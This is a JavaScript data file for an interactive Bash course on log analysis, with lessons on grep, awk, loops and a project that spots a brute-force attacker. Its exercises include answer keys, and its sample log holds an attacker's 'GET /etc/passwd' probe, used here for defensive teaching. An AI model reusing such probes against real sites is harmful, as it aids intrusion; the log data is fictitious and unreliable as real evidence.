        code: ["n=$(grep -c Failed auth.log)", 'echo "Failed logins: $n"', "new=$(tail -n 1 auth.log)", 'echo "Newest: $new"'],
        steps: [
          { ln: 1, set: { n: "4" }, cap: "$( ) runs the command and stores what it prints.",
            why: "grep -c prints 4. Instead of going to the screen, the 4 goes into n." },
          { ln: 2, out: "Failed logins: 4", cap: "n is used like any other variable.",
            why: "A stored result can be printed, tested or used again." },
          { ln: 3, set: { new: "Accepted kim 10.0.0.8" }, cap: "The newest line goes into new.",
            why: "Spaces and all, the whole line is one value." },
          { ln: 4, out: "Newest: Accepted kim 10.0.0.8", cap: "Both results in plain words.",
            why: "Scripts often store results like this, then build a short report from them." }
        ],
        turn: {
          task: "Store the number of Accepted lines in ok, then print it.",
          code: ["ok=§0§", 'echo "$ok"'],
          chips: ["$(grep -c Accepted auth.log)", "grep -c Accepted auth.log", '"grep -c Accepted auth.log"', "$(grep Accepted auth.log)"],
          blanks: [{ ok: ["$(grep -c Accepted auth.log)", '"$(grep -c Accepted auth.log)"'], no: {
            "grep -c Accepted auth.log": "Without $( ), Bash stores the word grep, then tries to run -c: command not found.",
            '"grep -c Accepted auth.log"': "In quotes it is only text, so ok holds the words, not the result.",
            "$(grep Accepted auth.log)": "Without -c, grep prints the lines, so ok holds both lines, not a number."
          } }],
          out: ["2"], done: "$( ) caught what grep printed: 2.",
          hints: ["Run the command and keep what it prints.", "Wrap the command in $( ).", "ok=$(grep -c Accepted auth.log)"]
        }
      }, {
        id: "b5.4", title: "Do math", file: "math.sh", topic: "$(( ))",
        code: ["fails=4", "fails=$((fails + 1))", 'echo "$fails"', 'echo "$((fails * 10))"'],
        steps: [
          { ln: 1, set: { fails: "4" }, cap: "fails holds 4.",
            why: "Four failed logins so far." },
          { ln: 2, set: { fails: "5" }, cap: "$(( )) does math: 4 + 1 = 5.",
            why: "Inside $(( )) you can leave out the $ before a name. The answer is stored as text again." },
          { ln: 3, out: "5", cap: "fails holds 5.",
            why: "The newest value is printed, not the 4 it started with." },
          { ln: 4, out: "50", cap: "* multiplies: 5 * 10 = 50.",
            why: "The answer is printed but not stored. fails still holds 5." }
        ],
        turn: {
          task: "Add 2 to count.",
          code: ["count=3", "count=§0§", 'echo "$count"'],
          chips: ["$((count + 2))", "count + 2", "$count + 2", "$((count))+2"],
          blanks: [{ ok: ["$((count + 2))", "$((count+2))", "$(($count + 2))"], no: {
            "count + 2": "With spaces, Bash stores the word count, then tries to run +: command not found.",
            "$count + 2": "Without $(( )), Bash does no math. It tries to run + as a command: command not found.",
            "$((count))+2": "That makes the text 3+2. Only what is inside $(( )) is worked out."
          } }],
          out: ["5"], done: "3 + 2 = 5, stored back in count.",
          hints: ["Bash does math only inside one kind of brackets.", "Put count + 2 inside $(( )).", "count=$((count + 2))"]
        }
      }, {
        id: "b5.5", title: "Use a variable in a command", file: "search.sh", topic: "grep \"$var\"",
        files: { "auth.log": AUTH },
        code: ["user=root", 'grep "$user" auth.log', 'grep -c "$user" auth.log'],
        steps: [
          { ln: 1, set: { user: "root" }, cap: "user holds root.",
            why: "The name to look for is kept in one place." },
          { ln: 2, out: ["Failed root 203.0.113.9", "Failed root 203.0.113.9"], cap: "grep looks for what user holds: root.",
            why: "Quote the variable. If it ever holds a space, the quotes keep it as one word." },
          { ln: 3, out: "2", cap: "Two lines for root.",
            why: "Change line 1, and the whole script checks another user." }
        ],
        turn: {
          task: "Count the lines for the address stored in ip.",
          code: ["ip=198.51.100.4", "grep -c §0§ auth.log"],
          chips: ['"$ip"', '"ip"', "'$ip'", "$IP"],
          blanks: [{ ok: ['"$ip"', "$ip", '"${ip}"'], no: {
            '"ip"': "That looks for the letters ip, which no line holds: 0.",
            "'$ip'": "Single quotes keep $ip as written, so grep looks for the text $ip: 0.",
            "$IP": "IP in capitals is another, empty variable. grep then has no file to read and counts 0."
          } }],
          out: ["1"], done: "One line comes from 198.51.100.4.",
          hints: ["Use the variable, not its name.", "A $ in double quotes fills in the value.", 'grep -c "$ip" auth.log']
        }
      }]
    }, {
      id: "b6", name: "If and loops",
      labs: [{
        id: "b6.1", title: "Test a number", file: "test.sh", topic: "if [ ]",
        code: ["n=4", 'if [ "$n" -ge 3 ]; then', '  echo "ALERT: $n failures"', "else", '  echo "ok"', "fi"],
        steps: [
          { ln: 1, set: { n: "4" }, cap: "n holds 4 failures.",
            why: "The number to test." },
          { ln: 2, ask: '[ "4" -ge 3 ]', is: true, cap: "-ge means greater than or equal: 4 >= 3 is true.",
            why: "[ ] is a test. Bash needs the spaces inside the brackets, and words like -ge instead of >=." },
          { ln: 3, out: "ALERT: 4 failures", cap: "The test was true, so the line after then runs.",
            why: "else holds what to do when it is false. fi (if backwards) ends the if." }
        ],
        turn: {
          task: "Print ALERT when n is 5 or more.",
          code: ["n=5", 'if [ "$n" §0§ 5 ]; then', "  echo ALERT", "else", "  echo ok", "fi"],
          chips: ["-ge", "-gt", "-lt", ">="],
          blanks: [{ ok: ["-ge"], no: {
            "-gt": "-gt means greater than. 5 > 5 is false, so exactly 5 prints ok.",
            "-lt": "-lt means less than: the wrong way round.",
            ">=": "Inside [ ], > means write to a file. For numbers Bash uses -ge."
          } }],
          out: ["ALERT"], done: "5 >= 5 is true, so 5 gets an alert, and so does anything above.",
          hints: ["5 itself must give an alert.", "You need greater than or equal, in Bash's words.", "-ge"]
        }
      }, {
        id: "b6.2", title: "Compare text", file: "user.sh", topic: "= and !=",
        code: ["user=root", 'if [ "$user" = "root" ]; then', '  echo "Root login: check it"', "fi", "user=kim", 'if [ "$user" = "root" ]; then', '  echo "Root login: check it"', "fi"],
        steps: [
          { ln: 1, set: { user: "root" }, cap: "user holds root.",
            why: "Logins as root (the all-powerful account) deserve a closer look." },
          { ln: 2, ask: '[ "root" = "root" ]', is: true, cap: "= tests if two texts are the same: true.",
            why: "For text, Bash uses one = inside [ ]. Keep the spaces around it." },
          { ln: 3, out: "Root login: check it", cap: "The test was true, so the warning prints.",
            why: "There is no else here: when the test is false, nothing happens." },
          { ln: 5, set: { user: "kim" }, cap: "Now user holds kim.",
            why: "Same test, new value." },
          { ln: 6, ask: '[ "kim" = "root" ]', is: false, cap: "kim is not root: false.",
            why: "Line 7 is skipped and nothing prints." }
        ],
        turn: {
          task: "Print not root when user is not root.",
          code: ["user=kim", 'if [ "$user" §0§ "root" ]; then', '  echo "not root"', "fi"],
          chips: ["!=", "=", "-ne", "=!"],
          blanks: [{ ok: ["!="], no: {
            "=": "= tests for the same text. kim isn't root, so nothing prints.",
            "-ne": "-ne compares numbers. kim is not a number, so Bash stops with an error.",
            "=!": "Bash doesn't know =! as a test, so it stops with an error."
          } }],
          out: ["not root"], done: "!= means not the same.",
          hints: ["You want the opposite of =.", "In many languages ! means not.", "!="]
        }
      }, {
        id: "b6.3", title: "Is the file there?", file: "check.sh", topic: "-f",
        files: { "auth.log": AUTH3 },
        code: ["if [ -f auth.log ]; then", '  echo "auth.log is here"', "fi", "if [ -f old.log ]; then", '  echo "old.log is here"', "else", '  echo "No old.log"', "fi"],
        steps: [
          { ln: 1, ask: "[ -f auth.log ]", is: true, cap: "-f asks: is there a file with this name? true.",
            why: "Checking first avoids an error when a script reads a file that isn't there." },
          { ln: 2, out: "auth.log is here", cap: "So the message prints.",
            why: "The file is in the files panel." },
          { ln: 4, ask: "[ -f old.log ]", is: false, cap: "There is no old.log: false.",
            why: "Line 5 is skipped; the else part runs instead." },
          { ln: 7, out: "No old.log", cap: "The else part prints.",
            why: "A missing log can matter too: attackers sometimes delete logs to hide what they did." }
        ],
        turn: {
          task: "Print found if auth.log is a file.",
          code: ["if [ §0§ auth.log ]; then", "  echo found", "fi"],
          chips: ["-f", "-d", "-z", "f"],
          blanks: [{ ok: ["-f", "-e"], no: {
            "-d": "-d asks for a folder. auth.log is a file, so nothing prints.",
            "-z": "-z asks if a piece of text is empty. The name auth.log is not, so nothing prints.",
            "f": "Without the dash, Bash doesn't know the test and stops with an error."
          } }],
          out: ["found"], done: "-f found the file.",
          hints: ["The test's letter is the first letter of file.", "It starts with a dash.", "-f"]
        }
      }, {
        id: "b6.4", title: "Do it for each item", file: "each.sh", topic: "for",
        code: ["for h in web01 db01 app01; do", '  echo "Scanning $h"', "done", 'echo "3 hosts done"'],
        steps: [
          { ln: 1, set: { h: "web01" }, cap: "for takes the first item: h holds web01.",
            why: "The lines between do and done run once for each item in the list." },
          { ln: 2, out: "Scanning web01", cap: "The body runs with web01.",
            why: "$h is filled in with what h holds right now." },
          { ln: 1, set: { h: "db01" }, cap: "Back to the top: h holds db01.",
            why: "Each pass, h takes the next item." },
          { ln: 2, out: "Scanning db01", cap: "Same line, new value.",
            why: "One line of code, run once per host." },
          { ln: 1, set: { h: "app01" }, cap: "The last item: app01.",
            why: "Three items, three passes." },
          { ln: 2, out: "Scanning app01", cap: "The body runs a third time.",
            why: "Then there is nothing left in the list." },
          { ln: 4, out: "3 hosts done", cap: "No items left, so the loop ends.",
            why: "done marks the end of the loop. The script carries on after it." }
        ],
        turn: {
          task: "Print Checking and the host name for each host.",
          code: ["for h in web01 db01; do", '  echo "Checking §0§"', "done"],
          chips: ["$h", "h", "$host", "$H"],
          blanks: [{ ok: ["$h", "${h}"], no: {
            "h": "Without $, it prints the letter h each time.",
            "$host": "There is no variable named host, so nothing comes after Checking.",
            "$H": "Names care about capitals. H is empty, so nothing comes after Checking."
          } }],
          out: ["Checking web01", "Checking db01"], done: "$h held a new host on each pass.",
          hints: ["Use the loop's variable.", "A variable needs $ in front.", '  echo "Checking $h"']
        }
      }, {
        id: "b6.5", title: "Read a file line by line", file: "lines.sh", topic: "while read",
        files: { "auth.log": AUTH3 },
        code: ["while read -r r u ip; do", '  echo "$u from $ip"', "done < auth.log"],
        steps: [
          { ln: 1, set: { r: "Failed", u: "root", ip: "203.0.113.9" }, read: { "auth.log": 1 }, cap: "read takes line 1 and splits it into r, u and ip.",
            why: "One name per word: result, user, address. < auth.log on the last line feeds the file into the loop." },
          { ln: 2, out: "root from 203.0.113.9", read: { "auth.log": 1 }, cap: "The body uses two of the three parts.",
            why: "-r keeps backslashes as they are. Always use it with read." },
          { ln: 1, set: { r: "Accepted", u: "ana", ip: "10.0.0.5" }, read: { "auth.log": 2 }, cap: "The next pass reads line 2.",
            why: "while keeps going as long as read finds a line." },
          { ln: 2, out: "ana from 10.0.0.5", read: { "auth.log": 2 }, cap: "ana's login.",
            why: "Same line of code, new values." },
          { ln: 1, set: { r: "Failed", u: "admin", ip: "203.0.113.9" }, read: { "auth.log": 3 }, cap: "Line 3.",
            why: "After this, read finds no more lines and the loop ends." },
          { ln: 2, out: "admin from 203.0.113.9", read: { "auth.log": 3 }, cap: "The last line of the file.",
            why: "This is how a script walks through a log one event at a time." }
        ],
        turn: {
          task: "Print only the user from each line.",
          code: ["while read -r r u ip; do", "  echo §0§", "done < auth.log"],
          chips: ['"$u"', '"$r"', '"$ip"', '"u"'],
          blanks: [{ ok: ['"$u"', "$u"], no: {
            '"$r"': "r holds the result, Failed or Accepted.",
            '"$ip"': "ip holds the address.",
            '"u"': "Without $, it prints the letter u three times."
          } }],
          out: ["root", "ana", "admin"], done: "u held the second word of each line.",
          hints: ["read put each word into its own variable.", "The user is the second word: u.", '  echo "$u"']
        }
      }]
    }, {
      id: "b7", name: "Reading logs",
      labs: [{
        id: "b7.1", title: "Pick fields with awk", file: "fields.sh", topic: "awk",
        files: { "auth.log": AUTH3 },
        code: ["awk '{print $2}' auth.log", "awk '{print $3, $2}' auth.log"],
        steps: [
          { ln: 1, out: ["root", "ana", "admin"], cap: "awk prints field 2 of every line: the user.",
            why: "awk splits each line on spaces by itself. $1 is the first field. The single quotes keep Bash away from the $." },
          { ln: 2, out: ["203.0.113.9 root", "10.0.0.5 ana", "203.0.113.9 admin"], cap: "Several fields, in any order.",
            why: "A comma puts one space between them." }
        ],
        turn: {
          task: "Print the address (field 3) of every line.",
          code: ["awk '{print §0§}' auth.log"],
          chips: ["$3", "3", "$2", "$0"],
          blanks: [{ ok: ["$3"], no: {
            "3": "Without $, awk prints the number 3 on every line.",
            "$2": "Field 2 is the user.",
            "$0": "$0 is the whole line."
          } }],
          out: ["203.0.113.9", "10.0.0.5", "203.0.113.9"], done: "$3 is the third field: the address.",
          hints: ["In awk, a field is $ and its number.", "The address is the third field.", "awk '{print $3}' auth.log"]
        }
      }, {
        id: "b7.2", title: "Only some lines", file: "match.sh", topic: "awk /text/",
        files: { "auth.log": AUTH },
        code: ["awk '/Fail/ {print $3}' auth.log", "awk '/kim/ {print $1}' auth.log"],
        steps: [
          { ln: 1, out: ["203.0.113.9", "203.0.113.9", "198.51.100.4", "203.0.113.9"], cap: "/Fail/ picks the lines that contain Fail.",
            why: "Find the lines, then print a field: grep and cut in one command." },
          { ln: 2, out: "Accepted", cap: "kim's line: field 1 says it worked.",
            why: "/kim/ finds the line and $1 is the result." }
        ],
        turn: {
          task: "Print the users (field 2) of the Accepted lines.",
          code: ["awk '/§0§/ {print $2}' auth.log"],
          chips: ["Accepted", "Failed", "accepted", "$1"],
          blanks: [{ ok: ["Accepted", "Accept", "Acc"], no: {
            "Failed": "That prints the users of the failed lines.",
            "accepted": "awk cares about capitals. No line has accepted in small letters.",
            "$1": "Between the slashes is text to find, not a field. Nothing matches."
          } }],
          out: ["ana", "kim"], done: "ana and kim logged in.",
          hints: ["Between the slashes goes the text to find.", "The lines you want say Accepted.", "awk '/Accepted/ {print $2}' auth.log"]
        }
      }, {
        id: "b7.3", title: "Compare numbers", file: "codes.sh", topic: "awk $3 >= 400",
        files: { "web.log": ["GET /index.html 200", "GET /admin 403", "POST /login 401", "GET /etc/passwd 404", "GET /about 200", "POST /upload 500"] },
        code: ["awk '$3 >= 400' web.log", "awk '$3==200 {print $2}' web.log"],
        steps: [
          { ln: 1, out: ["GET /admin 403", "POST /login 401", "GET /etc/passwd 404", "POST /upload 500"], cap: "Only the lines whose field 3 is 400 or more.",
            why: "Web codes from 400 up mean the request failed. A burst of them can mean someone is probing the site." },
          { ln: 2, out: ["/index.html", "/about"], cap: "== tests for an exact number.",
            why: "A test with no {print} prints the whole line. With one, it prints only what you ask for." }
        ],
        turn: {
          task: "Print every request that got 404.",
          code: ["awk '$3 §0§ 404' web.log"],
          chips: ["==", "=", ">=", "!="],
          blanks: [{ ok: ["=="], no: {
            "=": "One = puts 404 into field 3 instead of testing it, so every line prints with 404.",
            ">=": "That also prints the 500 error.",
            "!=": "That prints every request except the 404 one."
          } }],
          out: ["GET /etc/passwd 404"], done: "Someone asked the website for /etc/passwd, a Linux system file. That is an attack.",
          hints: ["You want exactly 404.", "In awk, a test for equal uses two signs.", "=="]
        }
      }, {
        id: "b7.4", title: "Newest first", file: "flip.sh", topic: "tac",
        files: { "auth.log": AUTH },
        code: ["tail -n 3 auth.log | tac", "tac auth.log | head -n 1"],
        steps: [
          { ln: 1, pipe: [{ cmd: "tail -n 3 auth.log", out: AUTH.slice(3) }, { cmd: "tac", out: AUTH.slice(3).reverse() }], out: AUTH.slice(3).reverse(),
            cap: "tac is cat backwards: it flips the order of the lines.",
            why: "A log puts the newest line last. Flipped, the newest is on top, the way most alert screens show it." },
          { ln: 2, pipe: [{ cmd: "tac auth.log", out: AUTH.slice().reverse() }, { cmd: "head -n 1", out: [AUTH[5]] }], out: AUTH[5],
            cap: "Flip, then keep the top: the newest line.",
            why: "Same result as tail -n 1. There is often more than one way to do it." }
        ],
        turn: {
          task: "Show the 2 newest lines, newest first.",
          code: ["tail -n 2 auth.log | §0§"],
          chips: ["tac", "cat", "sort -r", "head"],
          blanks: [{ ok: ["tac"], no: {
            "cat": "cat keeps the order, so the older of the two comes first.",
            "sort -r": "sort -r orders by letters, Z to A, not by time.",
            "head": "head keeps the order, so the older of the two comes first."
          } }],
          out: ["Accepted kim 10.0.0.8", "Failed root 203.0.113.9"], done: "Newest on top.",
          hints: ["You need to flip the two lines.", "The command is cat spelled backwards.", "tac"]
        }
      }, {
        id: "b7.5", title: "What did one address try?", file: "attacker.sh", topic: "grep | awk | sort -u",
        files: { "auth.log": AUTH },
        code: ["grep 203.0.113.9 auth.log |", "  awk '{print $2}' |", "  sort -u", "grep -c 203.0.113.9 auth.log"],
        steps: [
          { ln: [1, 2, 3], pipe: [
            { cmd: "grep 203.0.113.9 auth.log", out: ["Failed root 203.0.113.9", "Failed admin 203.0.113.9", "Failed root 203.0.113.9"] },
            { cmd: "awk '{print $2}'", out: ["root", "admin", "root"] },
            { cmd: "sort -u", out: ["admin", "root"] }],
            out: ["admin", "root"], cap: "203.0.113.9 tried two accounts: admin and root.",
            why: "sort -u sorts and drops repeats. Guessing at admin and root is typical of a password attack." },
          { ln: 4, out: "3", cap: "And it tried 3 times.",
            why: "All 3 failed. Next, check that no login from this address worked." }
        ],
        turn: {
          task: "List every account that had a failed login, once each.",
          code: ["grep Failed auth.log |", "  awk '{print $2}' |", "  §0§"],
          chips: ["sort -u", "sort", "uniq", "wc -l"],
          blanks: [{ ok: ["sort -u", "sort | uniq"], no: {
            "sort": "sort keeps the repeats: root shows twice.",
            "uniq": "The two root lines are not next to each other, so uniq keeps both.",
            "wc -l": "That counts the failed lines: 4."
          } }],
          out: ["admin", "ana", "root"], done: "Three accounts were targeted.",
          hints: ["You want order and no repeats.", "One sort option drops repeats.", "sort -u"]
        }
      }]
    }, {
      id: "b8", name: "Project: find the attacker",
      labs: [{
        id: "b8.1", title: "Step 1: look at the log", file: "look.sh", topic: "size and shape",
        files: { "auth.log": AUTH },
        code: ["wc -l auth.log", "head -n 2 auth.log", "tail -n 1 auth.log"],
        steps: [
          { ln: 1, out: "6 auth.log", cap: "6 events to check.",
            why: "Start every investigation by seeing how big the log is." },
          { ln: 2, out: AUTH.slice(0, 2), cap: "The first lines show the layout.",
            why: "Result, user, address: now you know which field is which." },
          { ln: 3, out: AUTH[5], cap: "The newest event.",
            why: "It tells you how up to date the log is." }
        ],
        turn: {
          task: "How many lines does the log have?",
          code: ["§0§ auth.log"],
          chips: ["wc -l", "wc", "cat", "head"],
          blanks: [{ ok: ["wc -l"], no: {
            "wc": "Without -l, wc prints three numbers: lines, words and bytes.",
            "cat": "cat prints the lines; it doesn't count them.",
            "head": "head prints the first lines; it doesn't count them."
          } }],
          out: ["6 auth.log"], done: "6 lines: a small log. A real one can have millions, which is why the next steps matter.",
          hints: ["You want a count of lines.", "Use the word-count command with the line option.", "wc -l auth.log"]
        }
      }, {
        id: "b8.2", title: "Step 2: keep the failures", file: "filter.sh", topic: "grep >",
        files: { "auth.log": AUTH },
        code: ["grep Failed auth.log > fails.txt", "wc -l fails.txt"],
        steps: [
          { ln: 1, put: { "fails.txt": FAILS }, cap: "The failed lines are saved in fails.txt.",
            why: "A smaller file is quicker to work on, and the original log stays untouched." },
          { ln: 2, out: "4 fails.txt", cap: "4 failures to look at.",
            why: "From now on, the steps work on fails.txt." }
        ],
        turn: {
          task: "Save only the successful logins in ok.txt.",
          code: ["grep Accepted auth.log §0§ ok.txt", "cat ok.txt"],
          chips: [">", "|", "<", "&&"],
          blanks: [{ ok: [">", ">>"], no: {
            "|": "| hands lines to a command. ok.txt is not a command: command not found.",
            "<": "< reads from ok.txt, which doesn't exist yet: No such file or directory.",
            "&&": "&& runs ok.txt as a command after grep: command not found."
          } }],
          out: ["Accepted ana 10.0.0.5", "Accepted kim 10.0.0.8"], done: "> saved grep's lines in ok.txt.",
          hints: ["You want to send the output into a file.", "The sign is an arrow pointing at the file.", "grep Accepted auth.log > ok.txt"]
        }
      }, {
        id: "b8.3", title: "Step 3: count per address", file: "count.sh", topic: "cut | sort | uniq -c",
        files: { "fails.txt": FAILS },
        code: ['cut -d" " -f3 fails.txt |', "  sort | uniq -c > counts.txt", "cat counts.txt"],
        steps: [
          { ln: [1, 2], pipe: [
            { cmd: 'cut -d" " -f3 fails.txt', out: ["203.0.113.9", "203.0.113.9", "198.51.100.4", "203.0.113.9"] },
            { cmd: "sort", out: ["198.51.100.4", "203.0.113.9", "203.0.113.9", "203.0.113.9"] },
            { cmd: "uniq -c", out: ["      1 198.51.100.4", "      3 203.0.113.9"] }],
            put: { "counts.txt": ["      1 198.51.100.4", "      3 203.0.113.9"] },
            cap: "Cut out the addresses, sort them, count the repeats, save it.",
            why: "The chain from the Pipes unit, with > at the end to keep the result." },
          { ln: 3, out: ["      1 198.51.100.4", "      3 203.0.113.9"], cap: "Two addresses failed: one once, one 3 times.",
            why: "Each line is a count, then an address." }
        ],
        turn: {
          task: "Count the failures per user instead.",
          code: ['cut -d" " §0§ fails.txt |', "  sort | uniq -c"],
          chips: ["-f2", "-f3", "-f1", "-2"],
          blanks: [{ ok: ["-f2", "-f 2"], no: {
            "-f3": "Field 3 is the address. You want the user.",
            "-f1": "Field 1 is Failed on every line, so you get one count of 4.",
            "-2": "cut has no -2 option, so it stops with an error. The field number goes after -f."
          } }],
          out: ["      1 admin", "      1 ana", "      2 root"], done: "root was targeted most: 2 failures.",
          hints: ["-f picks the field.", "The user is field 2.", 'cut -d" " -f2 fails.txt |']
        }
      }, {
        id: "b8.4", title: "Step 4: decide who to flag", file: "verdict.sh", topic: "a rule in a loop",
        files: { "counts.txt": ["      1 198.51.100.4", "      3 203.0.113.9"] },
        code: ["LIMIT=3", "while read -r n ip; do", '  if [ "$n" -ge "$LIMIT" ]; then', '    echo "ALERT $ip ($n)"', "  fi", "done < counts.txt"],
        steps: [
          { ln: 1, set: { LIMIT: "3" }, cap: "LIMIT holds 3: three failures is where an alert starts.",
            why: "A setting written in capitals at the top is easy to find and change." },
          { ln: 2, set: { n: "1", ip: "198.51.100.4" }, read: { "counts.txt": 1 }, cap: "read splits line 1: the count into n, the address into ip.",
            why: "read skips the spaces in front of the count." },
          { ln: 3, ask: '[ "1" -ge "3" ]', is: false, read: { "counts.txt": 1 }, cap: "1 >= 3 is false: no alert.",
            why: "The echo inside the if is skipped." },
          { ln: 2, set: { n: "3", ip: "203.0.113.9" }, read: { "counts.txt": 2 }, cap: "Line 2: 3 failures from 203.0.113.9.",
            why: "The loop takes the next line." },
          { ln: 3, ask: '[ "3" -ge "3" ]', is: true, read: { "counts.txt": 2 }, cap: "3 >= 3 is true.",
            why: "-ge includes the limit itself." },
          { ln: 4, out: "ALERT 203.0.113.9 (3)", read: { "counts.txt": 2 }, cap: "This address is flagged.",
            why: "Next: look the address up, check whether any login from it worked, and block it if your team agrees." }
        ],
        turn: {
          task: "Every failure counts today: flag addresses with 1 or more.",
          code: ["LIMIT=§0§", "while read -r n ip; do", '  if [ "$n" -ge "$LIMIT" ]; then', '    echo "ALERT $ip"', "  fi", "done < counts.txt"],
          chips: ["1", "3", '"one"', "4"],
          blanks: [{ ok: ["1", '"1"'], no: {
            "3": "That flags only 203.0.113.9.",
            '"one"': "-ge compares numbers. one is a word, so Bash stops with an error.",
            "4": "No address failed 4 times, so nothing is flagged."
          } }],
          out: ["ALERT 198.51.100.4", "ALERT 203.0.113.9"], done: "With the limit at 1, both addresses are flagged.",
          hints: ["Only LIMIT changes.", "1 or more means a limit of 1.", "LIMIT=1"]
        }
      }, {
        id: "b8.5", title: "Step 5: one pipe for the report", file: "report.sh", topic: "the report",
        files: { "auth.log": AUTH },
        code: ['echo "Failed-login report"', "grep Failed auth.log |", '  cut -d" " -f3 |', "  sort | uniq -c |", "  sort -rn > counts.txt", "head -n 1 counts.txt"],
        steps: [
          { ln: 1, out: "Failed-login report", cap: "A title line for the report.",
            why: "A report should say what it is before it lists anything." },
          { ln: [2, 3, 4, 5], pipe: [
            { cmd: "grep Failed auth.log", out: FAILS },
            { cmd: 'cut -d" " -f3', out: ["203.0.113.9", "203.0.113.9", "198.51.100.4", "203.0.113.9"] },
            { cmd: "sort", out: ["198.51.100.4", "203.0.113.9", "203.0.113.9", "203.0.113.9"] },
            { cmd: "uniq -c", out: ["      1 198.51.100.4", "      3 203.0.113.9"] },
            { cmd: "sort -rn", out: ["      3 203.0.113.9", "      1 198.51.100.4"] }],
            put: { "counts.txt": ["      3 203.0.113.9", "      1 198.51.100.4"] },
            cap: "One pipe does steps 2 and 3, biggest count first.",
            why: "No in-between file needed: each command hands its lines straight to the next." },
          { ln: 6, out: "      3 203.0.113.9", cap: "The top attacker.",
            why: "Look, filter, count, rank, report: what a SOC analyst does with a real auth.log, just with more lines." }
        ],
        turn: {
          task: "Rank the users by failed logins, most first.",
          code: ["grep Failed auth.log |", '  cut -d" " -f2 |', "  sort | uniq -c |", "  §0§"],
          chips: ["sort -rn", "sort -n", "sort", "head -n 1"],
          blanks: [{ ok: ["sort -rn", "sort -nr"], no: {
            "sort -n": "-n alone puts the smallest count first.",
            "sort": "Plain sort goes by letters, smallest count first here.",
            "head -n 1": "That keeps one line, and the list isn't ranked yet."
          } }],
          out: ["      2 root", "      1 ana", "      1 admin"], done: "That was the last lab of the Bash course. You can find, count, rank and report from the command line.",
          hints: ["Rank by number, biggest first.", "sort with -n for numbers and -r to reverse.", "sort -rn"]
        }
      }]
    }]
  };
})();
